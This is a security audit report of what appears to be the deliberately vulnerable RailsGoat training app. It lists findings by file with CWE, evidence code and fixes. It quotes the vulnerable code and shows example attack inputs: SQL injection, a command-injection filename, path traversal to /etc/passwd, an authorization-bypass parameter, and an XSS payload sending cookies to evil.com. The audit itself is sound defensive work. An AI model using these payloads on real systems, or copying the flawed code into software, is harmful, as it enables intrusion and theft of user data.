
## Dockerfile

### [LOW] Container runs as root (no USER directive)
- **File**: `Dockerfile:1-9`
- **CWE**: CWE-250
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
...
ADD . /myapp
```
- **Explanation**: The image never declares a `USER`, so the application runs as root inside the container. If the application is compromised (e.g., via RCE), the attacker gets root privileges in the container, easing container escape and tampering with the full filesystem. Add a non-root user (e.g., `RUN useradd app && USER app`).

## app/controllers/admin_controller.rb

### [HIGH] Mass Assignment via unsafe params in `update_user`
- **File**: `app/controllers/admin_controller.rb:39-45`
- **CWE**: CWE-915
- **Evidence**:
```ruby
user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
user_params ||= params[:user]

# Filter out password fields if blank to avoid validation errors
filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }

user.update(filtered_params)
```
- **Explanation**: The controller explicitly bypasses strong parameters with `to_unsafe_h` and passes attacker-controlled params straight to `user.update`. Any authenticated user who reaches this action can set `user[admin]=true` to escalate to administrator, change other users' attributes (e.g., email for password resets), or set a known password to take over accounts.

### [CRITICAL] Broken access control — admin authorization bypass via `admin_id=1`
- **File**: `app/controllers/admin_controller.rb:3,75-77`
- **CWE**: CWE-862
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
...
def admin_param
  params[:admin_id] != "1"
end
```
- **Explanation**: The `administrative` authorization check is skipped whenever `params[:admin_id] == "1"`. A non-privileged user can simply send `?admin_id=1` (or `admin_id=1` in the form body) to `dashboard`, `analytics`, `update_user`, or `delete_user` and bypass authorization entirely — e.g., `POST /admin/update_user?admin_id=1` with `user[admin]=true`, or `GET /admin/delete_user/1?admin_id=1` to delete arbitrary users. Additionally, `get_user` is exempted from the check on line 3, allowing any user to enumerate arbitrary user data by ID.

### [MEDIUM] SQL injection into column list via `custom_fields`
- **File**: `app/controllers/admin_controller.rb:10-17`
- **CWE**: CWE-89
- **Evidence**:
```ruby
fields = custom_fields.join(",")
...
@analytics = Analytics.hits_by_ip(params[:ip], fields)
```
- **Explanation**: `custom_fields` returns the raw keys of `params[:field]` (`params.require(:field).keys`), which are attacker-controlled. These keys are joined and interpolated into the SQL `SELECT` field list in `Analytics.hits_by_ip`. Rails does not parameterize column names, so a request with `field[__INJECT_SQL__]=x` injects arbitrary SQL into the query, enabling data exfiltration from other tables (e.g., via subselects in the projection).

## app/controllers/api/v1/mobile_controller.rb

### [CRITICAL] Authentication bypass via `skip_before_action :authenticated`
- **File**: `app/controllers/api/v1/mobile_controller.rb:3`
- **CWE**: CWE-287 (Improper Authentication) / CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```
class Api::V1::MobileController < ApplicationController
  skip_before_action :authenticated
```
- **Explanation**: All actions in this controller skip the application-wide authentication check. Any unauthenticated client can invoke `show` and `index` and retrieve records. Combined with the `mobile_request?` guard being a `before_action` that does not `halt` (it only returns a truthy/falsy value without `head :forbidden` or similar), it does not block non-mobile clients either. This exposes the endpoints to fully unauthenticated access.

### [HIGH] Arbitrary class constantization and unrestricted model data exposure (broken access control / mass data leak)
- **File**: `app/controllers/api/v1/mobile_controller.rb:10`, `:17`
- **CWE**: CWE-470 (Use of Externally-Controlled Input to Select Classes or Code, 'Unsafe Reflection') / CWE-639 (Authorization Bypass on ID)
- **Evidence**:
```
model = params[:class].classify.constantize
respond_with model.find(params[:id]).to_json
...
model = params[:class].classify.constantize
respond_with model.all.to_json
```
- **Explanation**: The `class` parameter is attacker-controlled and passed to `constantize`, allowing the client to instantiate any Ruby class and, more practically, any ActiveRecord model. With the missing authentication above, an attacker can dump all records of any model (e.g. `class=User` returns `User.all.to_json`, leaking password hashes, tokens, and PII) or fetch any record by ID. There is no allowlist of permitted models and no per-record authorization.

## app/controllers/application_controller.rb

### [HIGH] CSRF protection disabled (protect_from_forgery commented out)
- **File**: `app/controllers/application_controller.rb:9`
- **CWE**: CWE-352
- **Evidence**:
```
# Prevent CSRF attacks by raising an exception.
# For APIs, you may want to use :null_session instead.
#protect_from_forgery with: :exception
```
- **Explanation**: Rails' built-in CSRF protection is commented out for the entire application. Any state-changing action (transfers, profile updates, admin actions) can be triggered by an attacker hosting a malicious page that submits a forged request while the victim is authenticated. Since authentication is cookie/session-based, the browser automatically attaches credentials, letting the attacker perform actions as the victim. This is the classic "sea-surfing" flaw the comment dismisses.

### [MEDIUM] `sanitize_font` is a no-op passthrough (sanitization bypass)
- **File**: `app/controllers/application_controller.rb:58-60`
- **CWE**: CWE-79
- **Evidence**:
```
def sanitize_font(css)
  css
end
```
- **Explanation**: The helper exposed to views (`helper_method :sanitize_font`) claims to sanitize font/CSS input but returns the input unchanged. Any view or controller using it to render user-supplied CSS/style values will render them raw, allowing CSS injection or XSS (e.g., `expression()` in legacy engines, `url()` exfiltration, or injecting markup when output into HTML without further escaping). Attackers can supply malicious payloads through any input that flows into this sanitizer.

## app/controllers/benefit_forms_controller.rb

### [CRITICAL] Arbitrary class instantiation via user-controlled `constantize`
- **File**: `app/controllers/benefit_forms_controller.rb:12`
- **CWE**: CWE-470
- **Evidence**:
```ruby
file = params[:type].constantize.new(path)
```
- **Explanation**: The attacker fully controls the class name passed to `constantize`. Instantiating arbitrary classes with an attacker-controlled constructor argument can lead to remote code execution (e.g., classes whose initializers perform dangerous operations) or abuse of gadget classes. The broad bare `rescue` at line 14 masks errors, making exploitation easier to iterate on. The class should be an explicit allowlist (e.g., `%w[PdfFile ImageFile].include?(params[:type])`).

### [HIGH] Path traversal / arbitrary file read via `send_file`
- **File**: `app/controllers/benefit_forms_controller.rb:11-13`
- **CWE**: CWE-22
- **Evidence**:
```ruby
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: `params[:name]` is never sanitized or constrained to the upload directory. An attacker can request `name=/etc/passwd` (or `../../config/database.yml`) and `send_file` will stream any file readable by the application process, exposing secrets such as `config/master.key`, database credentials, or environment files. Even if the class constructor prepends a directory, `../` sequences may escape it.

### [MEDIUM] Missing authorization check on file download
- **File**: `app/controllers/benefit_forms_controller.rb:9-17`
- **CWE**: CWE-862
- **Evidence**:
```ruby
def download
 begin
   path = params[:name]
```
- **Explanation**: The `download` action never verifies that the requested file belongs to `current_user` (or that the user is authenticated/authorized at all, depending on `ApplicationController`). Any user can download any uploaded file by name, breaking access control over sensitive benefits documents.

### [MEDIUM] Uploaded files stored in publicly served directory
- **File**: `app/controllers/benefit_forms_controller.rb` (referenced at line 70)
- **CWE**: CWE-219
- **Evidence**:
```ruby
data_path = Rails.root.join("public", "data")
```
- **Explanation**: Benefit forms (sensitive personal/HR documents) are saved under `public/data`, which is served directly by the web server without authentication. Anyone knowing or guessing a filename (names are also enumerated by the `index` view) can bypass the app entirely and fetch the files directly, bypassing all Rails-level access control.

### [LOW] Filename used verbatim reflects extension validation only, potential filename issues
- **File**: `app/controllers/benefit_forms_controller.rb:36-37`
- **CWE**: CWE-434
- **Evidence**:
```ruby
allowed_extensions = %w[.pdf .doc .docx .jpg .jpeg .png]
file_extension = File.extname(file.original_filename).downcase
```
- **Explanation**: Validation relies solely on the client-supplied filename extension; there is no content-type/magic-byte check, and the original filename (line 59) appears to be used for storage, so an attacker can bypass the check with double extensions (e.g., `evil.php.pdf`) or craft filenames that interfere with the storage path. Impact is limited but enables storing mislabeled/malicious content.

## app/controllers/password_resets_controller.rb

### [CRITICAL] Insecure deserialization of user-controlled data via Marshal
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```ruby
user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: An attacker supplies an arbitrary serialized Ruby object in the `user` parameter. `Marshal.load` on untrusted input allows instantiating attacker-chosen objects, commonly leading to remote code execution via deserialization gadget chains (e.g., ERB/`Kernel#system` gadgets). Even without RCE, an attacker can deserialize a `User` object, set its password, and the subsequent `user.save!` resets any account's password — full authentication bypass. Additionally, there is no verification that the reset flow was authorized (no token check in `reset_password`).

### [HIGH] Predictable password reset tokens (unsalted MD5 of email plus user ID)
- **File**: `app/controllers/password_resets_controller.rb:47-50`
- **CWE**: CWE-640
- **Evidence**:
```ruby
def generate_token(id, email)
  hash = Digest::MD5.hexdigest(email)
  "#{id}-#{hash}"
end
```
- **Explanation**: The reset token is simply the user ID concatenated with an unsalted MD5 hash of the user's email address — both values are guessable or publicly known. An attacker who knows a victim's email can enumerate user IDs (or guess id=1) and compute the token themselves, then call `confirm_token` and reset the victim's password, taking over any account.

### [MEDIUM] Reflected XSS via `html_safe` on user input
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```ruby
flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: The attacker-controlled `email` parameter is interpolated into the flash message and marked `html_safe`, bypassing Rails' output escaping. A victim following a crafted link like `?email=<script>...` will execute attacker JavaScript in their browser, enabling session hijacking or phishing. (The `success` message on line 33 is also interpolated, but is safely escaped.)

_No other vulnerabilities found._

## app/controllers/pay_controller.rb

### [HIGH] Broken access control / IDOR in `destroy`
- **File**: `app/controllers/pay_controller.rb:28-36`
- **CWE**: CWE-639
- **Evidence**:
```
def destroy
  pay = Pay.find_by_id(params[:id])
  if pay.present? and pay.destroy
```
- **Explanation**: The record is looked up by ID only, with no check that it belongs to `current_user` (unlike `update_dd_info`, which scopes data to the current user). Any authenticated user can delete another user's direct-deposit/bank account record by supplying an arbitrary `id`, causing loss of payment data and potential payroll disruption.

### [HIGH] Unrestricted decryption oracle endpoint
- **File**: `app/controllers/pay_controller.rb:38-42`
- **CWE**: CWE-200 (Cryptographic flaw: exposed decryption oracle)
- **Evidence**:
```
decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
respond_to do |format|
  format.json { render json: {account_num: decrypted || "No Data" } }
end
```
- **Explanation**: The endpoint decrypts any ciphertext supplied by the client and returns the plaintext, with no verification that the value belongs to the requesting user (no ownership check, and no explicit authentication in this action). An attacker who obtains ciphertexts — e.g., the encrypted bank account numbers returned by the `show` action or stored/exposed elsewhere — can submit them here to recover plaintext bank account numbers of other users.

### [MEDIUM] Sensitive bank data exposed via `as_json` without attribute filtering
- **File**: `app/controllers/pay_controller.rb:24`
- **CWE**: CWE-359
- **Evidence**:
```
format.json { render json: {user: current_user.pay.as_json} }
```
- **Explanation**: `as_json` serializes every attribute of the `Pay` model, including sensitive fields such as bank account/routing numbers. Without explicit `only:` filtering or a constrained serializer, full financial details are exposed in the JSON response, increasing impact of session theft, XSS, or logging/proxy interception of responses.

## app/controllers/sessions_controller.rb

### [HIGH] Open Redirect via `url` parameter
- **File**: `app/controllers/sessions_controller.rb:12,26`
- **CWE**: CWE-601
- **Evidence**:
```ruby
path = params[:url].present? ? params[:url] : home_dashboard_index_path
...
redirect_to path
```
- **Explanation**: The `url` parameter is attacker-controlled and passed directly to `redirect_to` after successful login. An attacker can craft a login link such as `https://app.example.com/sessions/new?url=https://evil.example.com` (or `//evil.example.com`) which, once the victim authenticates, redirects them to the attacker-controlled site — a classic phishing vector (credential harvesting after a legitimate login). The value is never validated against a allowlist of relative paths or trusted hosts.

### [MEDIUM] Authentication bypass via non-expiring `auth_token` cookie with no regeneration/rotation controls
- **File**: `app/controllers/sessions_controller.rb:22`
- **CWE**: CWE-613
- **Evidence**:
```ruby
if params[:remember_me]
  cookies.permanent[:auth_token] = user.auth_token
```
- **Explanation**: The persistent authentication cookie stores the user's `auth_token` with a permanent (20-year) expiry and no `secure`/`httponly` flags specified (defaults depend on config, but none are set here). Since the token value is a static attribute on the user record, if it is ever leaked (e.g., via XSS or logs) it grants indefinite account access, and there's no per-session rotation or expiry on the token itself. Impact: long-lived session hijacking.

## app/controllers/tutorials_controller.rb

### [MEDIUM] ReDoS via vulnerable regex on user input (email endpoint)
- **File**: `app/controllers/tutorials_controller.rb:23-27`
- **CWE**: CWE-1333 (Inefficient Regular Expression Complexity)
- **Evidence**:
```
email_pattern = /^([a-zA-Z0-9_\-\.]+)@((\[[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.)|(([a-zA-Z0-9\-]+\.)+))([a-zA-Z]{2,4}|[0-9]{1,3})(\]?)$/
...
is_valid = email =~ email_pattern
```
- **Explanation**: The regex contains nested quantifiers/alternation over user-controlled input, causing catastrophic backtracking on inputs like a long string of `a.` characters before `@`. An attacker can send crafted `email` values to consume CPU per request, degrading or DoS-ing the server. Rails 8's default `Regexp.timeout` caps the hang at ~1s per match, but repeated requests still amplify resource consumption. The `redos_username` endpoint (line 57, `/^(a+)+$/`) has the same flaw with exponential backtracking.

### [LOW] Authentication bypass on tutorial endpoints
- **File**: `app/controllers/tutorials_controller.rb:3-4`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```
skip_before_action :has_info
skip_before_action :authenticated
```
- **Explanation**: All endpoints in this controller are unauthenticated. The ReDoS endpoints therefore allow any anonymous attacker to repeatedly trigger CPU-exhaustive regex matching without any credential or rate-limiting gate, making the ReDoS easier to exploit. If these endpoints are intended only for training/demo purposes, they should still be access-controlled or disabled in production.

## app/controllers/users_controller.rb

### [HIGH] SQL Injection in user lookup
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: The raw `params[:user][:id]` value is interpolated directly into the SQL WHERE clause. An attacker can submit e.g. `id' OR '1'='1` (or via the JSON endpoint, any crafted string) to retrieve or manipulate arbitrary user records, e.g. loading the admin user and then updating it via the code below. Use parameterized lookup: `User.find_by(id: params[:user][:id])`.

### [CRITICAL] Broken access control — any authenticated user can update any account (IDOR), including password change
- **File**: `app/controllers/users_controller.rb:26-35`
- **CWE**: CWE-639
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]

if user
  user.update(user_params_without_password)
  if params[:user][:password].present? && (params[:user][:password] == params[:user][:password_confirmation])
    user.password = params[:user][:password]
  end
```
- **Explanation**: `update` never verifies that the targeted user record belongs to `current_user`. Any authenticated user can pass another user's `id` and change that account's email, name, `admin` flag, and set a new password, fully taking over other accounts (including administrators). The victim's session is not required; the attacker can then log in with the new password.

### [HIGH] Mass assignment via `permit!` allows setting arbitrary attributes (e.g. `admin`) on registration
- **File**: `app/controllers/users_controller.rb:49-51`
- **CWE**: CWE-915
- **Evidence**:
```ruby
def user_params
  params.require(:user).permit!
end
```
- **Explanation**: `create` calls `User.new(user_params)` with every parameter permitted. An attacker registering an account can add `user[admin]=true` (or any other model attribute such as `id`) to the signup request and be created as an administrator. Replace with an explicit allowlist.

## app/controllers/work_info_controller.rb

### [HIGH] Insecure Direct Object Reference — access to other users' work info
- **File**: `app/controllers/work_info_controller.rb:4`
- **CWE**: CWE-639
- **Evidence**:
```ruby
@user = User.find_by(id: params[:user_id])
if !(@user) || @user.admin
```
- **Explanation**: The controller takes `user_id` directly from attacker-controlled params and only checks that the user exists and is not an admin. It never verifies that `params[:user_id]` corresponds to the currently authenticated user (e.g., `current_user`). Any authenticated user can supply another user's ID and view that user's work information, resulting in broken access control / IDOR and exposure of other users' sensitive employment data.

## app/models/benefits.rb

### [HIGH] Path traversal via attacker-controlled filename
- **File**: `app/models/benefits.rb:6-7`
- **CWE**: CWE-22
- **Evidence**:
```
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
```
- **Explanation**: `file.original_filename` comes from user-supplied upload metadata and is not sanitized. A filename like `../../config/initializers/evil.rb` or `../../../etc/passwd` allows writing arbitrary files outside `public/data`, leading to remote code execution (e.g., overwriting Rails initializers) or overwriting critical files.

### [CRITICAL] OS command injection in backup
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```
silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
```
- **Explanation**: The filename is interpolated into a shell command string. An attacker uploading a file with an `original_filename` such as `x; id > /tmp/pwned; #` (or using backticks/`$(...)`) achieves arbitrary command execution on the server with the application's privileges. Additionally, `backup == "true"` on line 10 compares to a string, so passing `true` (boolean) would skip backup—but the injection itself is the critical flaw.

_No other vulnerabilities found._

## app/models/user.rb

### [HIGH] Passwords hashed with unsalted MD5
- **File**: `app/models/user.rb:55` (also line 45)
- **CWE**: CWE-328 (Use of Weak Hash) / CWE-916
- **Evidence**:
```
def hash_password
  if will_save_change_to_password?
    self.password = Digest::MD5.hexdigest(self.password)
  end
end
```
- **Explanation**: Passwords are stored as fast, unsalted MD5 digests. If the user table is leaked, an attacker can crack all passwords rapidly with rainbow tables or GPU brute-forcing (identical passwords also produce identical hashes). A modern adaptive KDF (bcrypt/Argon2/PBKDF2) should be used instead. Additionally, `authenticate` compares raw MD5 hashes non-constant-time and raises different errors for "user doesn't exist" vs "Incorrect password" (line 44/48), enabling username enumeration — a LOW-severity flaw.

## app/models/work_info.rb

### [HIGH] Hardcoded encryption key used for SSN encryption
- **File**: `app/models/work_info.rb:29-32`
- **CWE**: CWE-321
- **Evidence**:
```
def key
  raise "Key Missing" unless KEY.present?
  KEY
end
```
- **Explanation**: The encryption key is sourced from a static constant `KEY` (a hardcoded/global secret shared by all records) rather than per-user or environment-managed key material. Anyone with source or repo access (or who extracts it once) can decrypt every user's SSN. Combined with `aes.key = key[0..31]`, the key is a static, truncated value applied system-wide, making database exfiltration fully decryptable by an attacker who recovers this one secret.

### [MEDIUM] Unauthenticated AES-CBC encryption (padding oracle / tampering)
- **File**: `app/models/work_info.rb:21-27`
- **CWE**: CWE-327
- **Evidence**:
```
aes = OpenSSL::Cipher.new(cipher_type)
aes.decrypt
aes.key = key[0..31]
aes.iv = iv if iv != nil
aes.update(self.encrypted_ssn) + aes.final
```
- **Explanation**: `aes-256-cbc` is used with no MAC/HMAC (e.g., AES-GCM or encrypt-then-MAC). CBC decryption raises on padding errors, so any endpoint that decrypts and reflects success/failure enables a padding-oracle attack to recover plaintext SSNs offline. Additionally, an attacker with write access to the DB can tamper with `encrypted_ssn` ciphertext (bit-flipping) without detection.

### [LOW] Plaintext SSN storage — encryption hook disabled
- **File**: `app/models/work_info.rb:5`
- **CWE**: CWE-312
- **Evidence**:
```
#before_save :encrypt_ssn
```
- **Explanation**: The `before_save :encrypt_ssn` callback is commented out, so the SSN entered on a record is persisted in the `SSN` column in plaintext (the `encrypt_ssn` method is only invoked manually if ever). Any DB read access, SQL injection elsewhere, or log/backup exposure leaks SSNs directly.

## app/views/layouts/shared/_header.html.erb

### [HIGH] Stored/Reflected XSS via `html_safe` on user-controlled data
- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```erb
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: Calling `html_safe` on `current_user.first_name` bypasses Rails' output escaping, injecting the raw string into the HTML. If an attacker can control their own first name (e.g., via registration or the account settings page linked here), they can store a payload such as `<script>fetch('https://evil.com?c='+document.cookie)</script>` or `<img src=x onerror=...>`. The payload executes in the session of every user who views a page using this layout — including admins — enabling session hijacking, credential theft, or privileged actions via CSRF from the victim's browser. The developer comment confirms the unsafe assumption that `html_safe` marks content as trusted.

## app/views/sessions/new.html.erb

### [HIGH] Reflected XSS via location.hash written with document.write
- **File**: `app/views/sessions/new.html.erb:84-89`
- **CWE**: CWE-79
- **Evidence**:
```js
var hashParam = location.hash.split("#")[1];
if (hashParam) {
  var paramName = hashParam.split('=')[0];
  var paramValue = decodeURIComponent(hashParam.split('=')[1]);
  // VULNERABLE: Directly writing user input to DOM
  document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
}
```
- **Explanation**: The value of the URL fragment is attacker-controlled, decoded, and concatenated directly into a `document.write` sink without sanitization. A victim following a crafted link such as `https://site/sessions/new#lang=<img src=x onerror=alert(document.cookie)>` triggers arbitrary JavaScript execution on the login page. Because fragments are not sent to the server, this DOM XSS bypasses any server-side filtering and can be used to steal credentials entered into the login form (e.g., keylogging form fields), phish via DOM manipulation, or exfiltrate sessions. Fix: never pass untrusted data to `document.write`; render it via `textContent` after strict allow-list validation (e.g., only known language codes).

## config/initializers/constants.rb

### [HIGH] Hardcoded cryptographic secrets in source code
- **File**: `config/initializers/constants.rb`:2-3
- **CWE**: CWE-798
- **Evidence**:
```
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"

RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: The access token salt and encryption IV are hardcoded in the repository. Anyone with access to the source (or a leaked repo) obtains the values used to derive/hash access tokens and to encrypt data, allowing token forgery and decryption of ciphertext. Secrets should be provided via environment variables or a secrets manager (e.g., Rails `credentials` / `ENV`), and the exposed values rotated.

## config/initializers/key.rb

### [LOW] Hardcoded cryptographic key in source code
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
else
  KEY = "123456789101112123456789101112123456789101112"
end
```
- **Explanation**: A cryptographic key is hardcoded in the source and checked into version control, so anyone with access to the repository (or the deployed non-production artifact) knows the key. Since the production branch is empty, any code referencing `KEY` in production will raise `NameError` (availability issue), while in development/test environments all cryptography using `KEY` (e.g., encryption/token signing) is trivially reproducible by an attacker who obtains the source. Impact is limited because production does not load this value, hence LOW severity. The key should be loaded from environment variables or Rails encrypted credentials in all environments.

## config/initializers/session_store.rb

### [MEDIUM] Session cookie without HttpOnly flag, stealable via XSS
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The session cookie is explicitly marked `httponly: false`, making it readable by client-side JavaScript. Any XSS vulnerability in the application allows an attacker to steal the session cookie (`document.cookie`) and hijack the victim's authenticated session. Additionally, the session cookie does not set `secure: true`, so it may be transmitted over plain HTTP. Fix: use `httponly: true, secure: true` (Rails defaults HttpOnly to true when unspecified).

## openshift-configs/Dockerfile

### [LOW] Outdated, EOL base image with unpatched vulnerabilities
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components)
- **Evidence**:
```
FROM ruby:2.6.5
```
- **Explanation**: Ruby 2.6.5 (and the underlying Debian Buster image) reached end-of-life and no longer receives security patches. It is known to be affected by multiple CVEs (e.g., Ruby RCE/DoS issues such as CVE-2021-41817, CVE-2022-28739, and numerous OpenSSL/libssl flaws in the base OS). Any application built on this image inherits these unpatched vulnerabilities, which are remotely exploitable depending on how the Ruby runtime processes untrusted input (e.g., ReDoS or heap overflow via crafted strings/dates). The image should be rebuilt on a supported, patched base (e.g., `ruby:3.x-slim`) and scanned regularly.
